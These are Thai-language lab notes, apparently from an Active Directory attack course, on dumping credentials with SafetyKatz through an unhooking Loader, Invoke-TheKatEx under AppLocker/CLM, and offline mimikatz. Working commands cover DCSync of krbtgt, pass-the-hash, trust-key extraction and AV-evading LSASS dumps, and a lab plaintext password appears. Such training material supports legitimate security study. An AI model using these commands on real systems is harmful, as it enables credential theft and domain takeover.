```powershell
มี Defender + AppLocker?
│
├── ไม่มี AppLocker → SafetyKatz ผ่าน Loader (รูปแบบที่ 1)
│
├── มี AppLocker + CLM → Invoke-TheKatEx.ps1 (รูปแบบที่ 2)
│
└── อยู่บน student VM + มี dump file → mimikatz.exe ตรงๆ (รูปแบบที่ 3)
```

### รูปแบบที่ 1: `SafetyKatz.exe` ผ่าน `Loader.exe` — รูปแบบหลักที่ใช้บ่อยสุด

**เปรียบเหมือนจ้างนายหน้า (Loader) ให้ไปโทรสั่งของ (SafetyKatz) แทน ไม่ต้องออกตัวเอง**

วิธีใช้:

```powershell
Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe -args "sekurlsa::evasive-keys" "exit"
```

ทำไมต้องผ่าน Loader ด้วย? เพราะ Loader ทำ unhook ก่อน จึงหลบ Defender ได้ดีกว่ารัน SafetyKatz ตรงๆ

ใช้ทำอะไรในแล็บบ้าง (แยกตาม command):

| Command ที่ใส่ใน args                          | เจอในแล็บตอนไหน              | ได้อะไร                                             |
| ---------------------------------------------- | ---------------------------- | --------------------------------------------------- |
| `sekurlsa::evasive-keys`                       | LO 7, LO 8, LO 13            | AES256 + NTLM hash ของ user ที่ login อยู่บนเครื่อง |
| `lsadump::evasive-lsa /patch`                  | LO 8 (บน DC)                 | hash ของทุก account ใน domain                       |
| `lsadump::evasive-dcsync /user:dcorp\krbtgt`   | LO 8, 12, 15, 16, 17, 18, 19 | hash krbtgt สำหรับทำ Golden Ticket                  |
| `token::elevate` + `lsadump::evasive-sam`      | LO 11                        | DSRM admin hash (local admin ของ DC)                |
| `sekurlsa::evasive-pth /ntlm:... /run:cmd.exe` | LO 11                        | เปิด cmd ใหม่ด้วย credential คนอื่น (Pass-the-Hash) |
| `lsadump::evasive-trust /patch`                | LO 18, LO 20                 | Trust key ระหว่าง domain สำหรับข้าม domain          |
| `lsadump::evasive-dcsync /user:mcorp\krbtgt`   | LO 19                        | hash krbtgt ของ parent domain                       |

---

### รูปแบบที่ 2: `Invoke-TheKatEx.ps1` — ใช้ตอน AppLocker บล็อก .exe

**เปรียบเหมือนซ่อนมีดไว้ใน PowerPoint ผ่านประตูตรวจอาวุธ**

เกิดขึ้นตอน LO 7 เพราะเครื่อง `dcorp-adminsrv` มี **AppLocker + Constrained Language Mode** ทำให้:

- รัน `Loader.exe` ไม่ได้ → โดน block
- dot source script ไม่ได้ → `. .\Invoke-TheKat.ps1` ใช้ไม่ได้ใน CLM

เลยต้องทำ PowerShell script ที่ฝัง command ไว้ข้างในเองแล้ว copy ไปวางที่ `C:\Program Files\` (ที่ AppLocker อนุญาต) แล้วรัน

ใช้ทำอะไร:

**ไฟล์แรก** `Invoke-TheKatEx-keys-stdX.ps1` → ดึง `sekurlsa::evasive-ekeys` จาก dcorp-adminsrv เจอ credentials ของ `appadmin` และ `svcadmin`

**ไฟล์ที่สอง** `Invoke-TheKatEx-vault-stdX.ps1` → รัน `vault::cred /patch` เจอ password ของ `srvadmin` แบบ plaintext `TheKeyUs3ron@anyMachine!` ที่เก็บไว้ใน Scheduled Task

---

### รูปแบบที่ 3: `mimikatz.exe` ตรงๆ — ใช้ offline บน student VM

**เปรียบเหมือนใช้มีดในบ้านตัวเอง ไม่มีตำรวจมาดู**

ใช้ตอน LO 23 เท่านั้น เพราะ scenario นั้นต้องอ่าน LSASS dump file ที่ขโมยมาจากเครื่องอื่น (eu-sql) แล้วเอามาอ่านบนเครื่อง student VM ที่ปิด Defender

```
mimikatz.exe "sekurlsa::minidump C:\AD\Tools\studentshareX\reverseX.dmp" "sekurlsa::ekeys" "exit"
```

กระบวนการทั้งหมดคือ:

1. ไปรัน `minidumpdotnet.dll` บน eu-sql ผ่าน SQL link → dump LSASS ออกมา
2. ไฟล์ dump ถูกบันทึกแบบกลับหัว (reversed bytes) ไว้เพื่อหลบ AV
3. exfiltrate ไฟล์ dump กลับมาที่ student share
4. รัน `Reverse.exe` เพื่อ flip bytes กลับ
5. รัน `mimikatz.exe` บน student VM เพื่ออ่าน dump ดึง credentials